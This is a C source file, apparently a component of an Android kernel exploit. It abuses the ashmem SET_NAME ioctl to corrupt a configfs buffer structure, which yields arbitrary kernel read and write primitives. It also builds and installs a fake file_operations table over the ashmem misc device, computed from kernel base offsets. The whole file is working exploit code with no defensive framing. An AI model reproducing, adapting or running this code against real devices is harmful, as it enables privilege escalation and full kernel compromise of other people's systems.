/* SPDX-License-Identifier: GPL-2.0 */
#define _GNU_SOURCE

#include "kernwrite.h"

#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/stat.h>
#include <sys/sysmacros.h>
#include <unistd.h>

#define C05_KERNWRITE_SET_NAME_INPUT_SIZE 256U
#define C05_KERNWRITE_CFG_BLOB_LEN \
    ((size_t)C05_CFG_BIN_BUFFER_SIZE_OFF + sizeof(uint64_t) - \
     C05_KERNWRITE_ASHMEM_PREFIX_LEN + 1U)

_Static_assert(C05_KERNWRITE_ASHMEM_PREFIX_LEN == 11U,
               "C.05 ashmem name prefix must match the known layout");
_Static_assert(C05_KERNWRITE_CFG_BLOB_LEN <=
                   C05_KERNWRITE_SET_NAME_INPUT_SIZE,
               "configfs carrier must fit ASHMEM_SET_NAME input");
_Static_assert(C05_CFG_BIN_BUFFER_SIZE_OFF + sizeof(uint64_t) <=
                   C05_ASHMEM_NAME_SIZE,
               "configfs carrier exceeds ashmem_area::name");

static void put_u64(void *dst, uint64_t value)
{
    memcpy(dst, &value, sizeof(value));
}

uint64_t c05_kernel_addr(uint64_t kernel_base, uint64_t image_offset)
{
    return kernel_base + image_offset;
}

uint64_t c05_ashmem_misc(uint64_t kernel_base)
{
    return c05_kernel_addr(kernel_base, C05_OFF_ASHMEM_MISC);
}

uint64_t c05_ashmem_misc_fops_slot(uint64_t kernel_base)
{
    return c05_kernel_addr(kernel_base, C05_OFF_ASHMEM_MISC_FOPS);
}

uint64_t c05_ashmem_real_fops(uint64_t kernel_base)
{
    return c05_kernel_addr(kernel_base, C05_OFF_ASHMEM_FOPS);
}

uint64_t c05_configfs_read_bin(uint64_t kernel_base)
{
    return c05_kernel_addr(kernel_base, C05_OFF_CONFIGFS_READ_BIN);
}

uint64_t c05_configfs_write_bin(uint64_t kernel_base)
{
    return c05_kernel_addr(kernel_base, C05_OFF_CONFIGFS_WRITE_BIN);
}

uint64_t c05_ashmem_field(uint64_t ashmem_area, uint64_t field_offset)
{
    return ashmem_area + field_offset;
}

void c05_kernwrite_build_fops(
    void *table, size_t table_size, uint64_t kernel_base,
    enum c05_kernwrite_fops_read_mode read_mode)
{
    uint8_t *fops = (uint8_t *)table;

    if (fops == NULL || table_size < C05_KERNWRITE_FOPS_SIZE)
        return;

    memset(fops, 0, table_size);
    put_u64(fops + C05_KERNWRITE_FOPS_LLSEEK_OFF,
            c05_kernel_addr(kernel_base, C05_OFF_ASHMEM_LLSEEK));
    if (read_mode == C05_KERNWRITE_FOPS_READ_CONFIGFS)
        put_u64(fops + C05_KERNWRITE_FOPS_READ_OFF,
                c05_configfs_read_bin(kernel_base));
    put_u64(fops + C05_KERNWRITE_FOPS_WRITE_OFF,
            c05_configfs_write_bin(kernel_base));
    put_u64(fops + C05_KERNWRITE_FOPS_IOCTL_OFF,
            c05_kernel_addr(kernel_base, C05_OFF_ASHMEM_IOCTL));
    put_u64(fops + C05_KERNWRITE_FOPS_COMPAT_IOCTL_OFF,
            c05_kernel_addr(kernel_base, C05_OFF_COMPAT_ASHMEM_IOCTL));
    put_u64(fops + C05_KERNWRITE_FOPS_MMAP_OFF,
            c05_kernel_addr(kernel_base, C05_OFF_ASHMEM_MMAP));
    put_u64(fops + C05_KERNWRITE_FOPS_OPEN_OFF,
            c05_kernel_addr(kernel_base, C05_OFF_ASHMEM_OPEN));
    /* A carrier-backed table must not inherit a stale stack return address. */
    put_u64(fops + C05_KERNWRITE_FOPS_FLUSH_OFF, 0);
    put_u64(fops + C05_KERNWRITE_FOPS_RELEASE_OFF,
            c05_kernel_addr(kernel_base, C05_OFF_ASHMEM_RELEASE));
}

static int copy_used_path(char *used_path, size_t used_path_size,
                          const char *path)
{
    size_t length;

    if (used_path == NULL || used_path_size == 0)
        return 0;
    length = strlen(path);
    if (length + 1 > used_path_size) {
        errno = ENAMETOOLONG;
        return -1;
    }
    memcpy(used_path, path, length + 1);
    return 0;
}

int c05_kernwrite_open_ashmem(const char *preferred_path,
                              char *used_path, size_t used_path_size)
{
    struct stat reference;
    unsigned int reference_dev;
    DIR *directory;
    struct dirent *entry;
    int fd;

    if (preferred_path != NULL) {
        fd = open(preferred_path, O_WRONLY | O_CLOEXEC);
        if (fd < 0)
            return -1;
        if (copy_used_path(used_path, used_path_size, preferred_path) != 0) {
            int saved_errno = errno;
            close(fd);
            errno = saved_errno;
            return -1;
        }
        return fd;
    }

    if (stat("/dev/ashmem", &reference) == 0 &&
        S_ISCHR(reference.st_mode)) {
        reference_dev = (unsigned int)reference.st_rdev;
    } else {
        reference_dev = (unsigned int)makedev(10, 58);
    }

    directory = opendir("/dev");
    if (directory == NULL)
        return -1;

    fd = -1;
    while ((entry = readdir(directory)) != NULL) {
        struct stat candidate;
        char path[sizeof("/dev/") + 256];

        if (strncmp(entry->d_name, "ashmem", 6) != 0)
            continue;
        if (snprintf(path, sizeof(path), "/dev/%s", entry->d_name) < 0)
            continue;
        if (stat(path, &candidate) != 0 || !S_ISCHR(candidate.st_mode))
            continue;
        if ((unsigned int)candidate.st_rdev != reference_dev)
            continue;

        fd = open(path, O_WRONLY | O_CLOEXEC);
        if (fd < 0)
            continue;
        if (copy_used_path(used_path, used_path_size, path) != 0) {
            int saved_errno = errno;
            close(fd);
            fd = -1;
            errno = saved_errno;
        }
        break;
    }
    closedir(directory);
    return fd;
}

void c05_kernwrite_init(struct c05_kernwrite *kw, int ashmem_fd,
                        uint64_t kernel_base)
{
    if (kw == NULL)
        return;
    kw->ashmem_fd = ashmem_fd;
    kw->kernel_base = kernel_base;
    kw->armed_oracle = 0;
    kw->read_armed = 0;
}

int c05_ashmem_set_name_zero_carrier(int ashmem_fd,
                                     const void *blob, size_t len)
{
    const uint8_t *bytes = (const uint8_t *)blob;
    uint8_t name[C05_KERNWRITE_SET_NAME_INPUT_SIZE];
    size_t i;

    if (ashmem_fd < 0 || (bytes == NULL && len != 0) ||
        len >= sizeof(name)) {
        errno = EINVAL;
        return -1;
    }

    /* A nonzero carrier lets each later SET_NAME pass preserve bytes after
     * the current NUL.  The reverse pass then installs the requested zeros. */
    memset(name, 0x41, sizeof(name));
    for (i = 0; i < len; ++i)
        name[i] = bytes[i] != 0 ? bytes[i] : 1;
    name[len] = 0;
    if (ioctl(ashmem_fd, (unsigned long)C05_ASHMEM_SET_NAME, name) != 0)
        return -1;

    for (i = len; i > 0; --i) {
        size_t j;

        if (bytes[i - 1] != 0)
            continue;
        memset(name, 0x41, sizeof(name));
        for (j = 0; j + 1 < i; ++j)
            name[j] = bytes[j] != 0 ? bytes[j] : 1;
        name[i - 1] = 0;
        if (ioctl(ashmem_fd, (unsigned long)C05_ASHMEM_SET_NAME, name) != 0)
            return -1;
    }
    return 0;
}

int c05_kernwrite_prepare(struct c05_kernwrite *kw, uint64_t target,
                          size_t len)
{
    uint8_t blob[C05_KERNWRITE_CFG_BLOB_LEN];
    const size_t prefix = C05_KERNWRITE_ASHMEM_PREFIX_LEN;

    if (kw == NULL || kw->ashmem_fd < 0 || len > UINT32_MAX ||
        C05_CFG_MUTEX_OFF < prefix || C05_CFG_NEEDS_READ_FILL_OFF < prefix ||
        C05_CFG_BIN_BUFFER_OFF < prefix ||
        C05_CFG_BIN_BUFFER_SIZE_OFF < prefix) {
        errno = EINVAL;
        return -1;
    }

    memset(blob, 0x41, sizeof(blob));
    /* Zero the mutex/read/write state as one carrier region, as stage1 does. */
    memset(blob + C05_CFG_MUTEX_OFF - prefix, 0,
           sizeof(blob) - (C05_CFG_MUTEX_OFF - prefix));
    put_u64(blob + C05_CFG_MUTEX_OFF - prefix, 0);
    put_u64(blob + C05_CFG_NEEDS_READ_FILL_OFF - prefix, 0);
    put_u64(blob + C05_CFG_BIN_BUFFER_OFF - prefix, target);
    /* The 8-byte size store also clears C05_CFG_CB_MAX_SIZE_OFF. */
    put_u64(blob + C05_CFG_BIN_BUFFER_SIZE_OFF - prefix,
            (uint64_t)(uint32_t)len);

    kw->read_armed = 0;
    kw->armed_oracle = 0;
    return c05_ashmem_set_name_zero_carrier(kw->ashmem_fd, blob,
                                             sizeof(blob));
}

ssize_t c05_kern_write(struct c05_kernwrite *kw, uint64_t target,
                       const void *input, size_t len)
{
    ssize_t result;

    if (kw == NULL || kw->ashmem_fd < 0 || (input == NULL && len != 0)) {
        errno = EINVAL;
        return -1;
    }
    if (c05_kernwrite_prepare(kw, target, len) != 0)
        return -1;
    result = pwrite(kw->ashmem_fd, input, len, 0);
    return result;
}

int c05_kern_read32(struct c05_kernwrite *kw, uint64_t target,
                    const struct c05_kernwrite_read_oracle *oracle,
                    uint32_t *value)
{
    uint64_t pointer = target;
    ssize_t written;

    if (kw == NULL || kw->ashmem_fd < 0 || oracle == NULL ||
        oracle->read_u32 == NULL || value == NULL ||
        oracle->data_address == 0) {
        errno = EINVAL;
        return -1;
    }
    if (!kw->read_armed || kw->armed_oracle != oracle->data_address) {
        if (c05_kernwrite_prepare(kw, oracle->data_address,
                                  sizeof(pointer)) != 0)
            return -1;
        kw->read_armed = 1;
        kw->armed_oracle = oracle->data_address;
    }

    written = pwrite(kw->ashmem_fd, &pointer, sizeof(pointer), 0);
    if (written != (ssize_t)sizeof(pointer))
        return -1;
    return oracle->read_u32(oracle->opaque, value);
}

int c05_kern_read64(struct c05_kernwrite *kw, uint64_t target,
                    const struct c05_kernwrite_read_oracle *oracle,
                    uint64_t *value)
{
    uint32_t low;
    uint32_t high;

    if (value == NULL) {
        errno = EINVAL;
        return -1;
    }
    if (c05_kern_read32(kw, target, oracle, &low) != 0 ||
        c05_kern_read32(kw, target + sizeof(low), oracle, &high) != 0)
        return -1;
    *value = ((uint64_t)high << 32) | low;
    return 0;
}

int c05_kernwrite_install_fake_fops(
    const struct c05_kernwrite *kw, uint64_t fake_fops,
    const struct c05_kernwrite_fops_hooks *hooks)
{
    if (kw == NULL || hooks == NULL || hooks->install == NULL ||
        fake_fops == 0 || (fake_fops & 3U) != 0) {
        errno = EINVAL;
        return -1;
    }
    return hooks->install(hooks->opaque,
                          c05_ashmem_misc_fops_slot(kw->kernel_base),
                          fake_fops);
}

int c05_kernwrite_restore_real_fops(
    const struct c05_kernwrite *kw,
    const struct c05_kernwrite_fops_hooks *hooks)
{
    if (kw == NULL || hooks == NULL || hooks->restore == NULL) {
        errno = EINVAL;
        return -1;
    }
    return hooks->restore(hooks->opaque,
                          c05_ashmem_misc_fops_slot(kw->kernel_base),
                          c05_ashmem_real_fops(kw->kernel_base));
}
